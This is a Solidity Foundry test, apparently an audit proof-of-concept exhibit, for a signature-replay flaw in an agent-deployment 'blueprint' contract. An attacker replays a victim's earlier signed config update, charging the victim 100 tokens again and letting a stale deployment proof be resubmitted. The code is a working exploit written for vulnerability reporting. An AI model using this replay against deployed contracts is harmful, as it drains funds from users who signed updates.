// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L01_r1 is ExhibitHarness {
    string private constant CONFIG1 = "config-one";
    string private constant CONFIG2 = "config-two";
    string private constant PROOF1 = "proof-one";
    string private constant PROOF2 = "proof-two";

    function exploit() internal override {
        uint256 alicePk = 0xA11CE;
        address alice = vm.addr(alicePk);
        address bob = address(0xB0B);

        _setup(alice);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("replay-project");
        bytes32 req = _createAndPickup(pid, alice);

        bytes memory sig1 = _sign(alicePk, pid, CONFIG1);
        _updateAs(alice, pid, req, CONFIG1, sig1);
        _submitProof(pid, req, PROOF1);

        bytes memory sig2 = _sign(alicePk, pid, CONFIG2);
        _updateAs(alice, pid, req, CONFIG2, sig2);
        _submitProof(pid, req, PROOF2);

        assertEq(blueprint.getDeploymentProof(req), PROOF2, "proof2 not set");

        uint256 balBefore = mockToken.balanceOf(alice);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, CONFIG1, sig1);
        uint256 balAfter = mockToken.balanceOf(alice);

        assertEq(balBefore - balAfter, 100e18, "replay did not charge victim");
        assertEq(blueprint.getDeploymentProof(req), PROOF2, "proof changed on replay");

        _submitProof(pid, req, PROOF1);
        assertEq(blueprint.getDeploymentProof(req), PROOF1, "stale proof not overwritten");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup(bytes32 pid, address alice) private returns (bytes32 req) {
        vm.prank(alice);
        req = blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "serverURL", address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _sign(uint256 pk, bytes32 pid, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _updateAs(address caller, bytes32 pid, bytes32 req, string memory config, bytes memory sig) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, config, sig);
    }

    function _submitProof(bytes32 pid, bytes32 req, string memory proof) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, req, proof);
    }
}
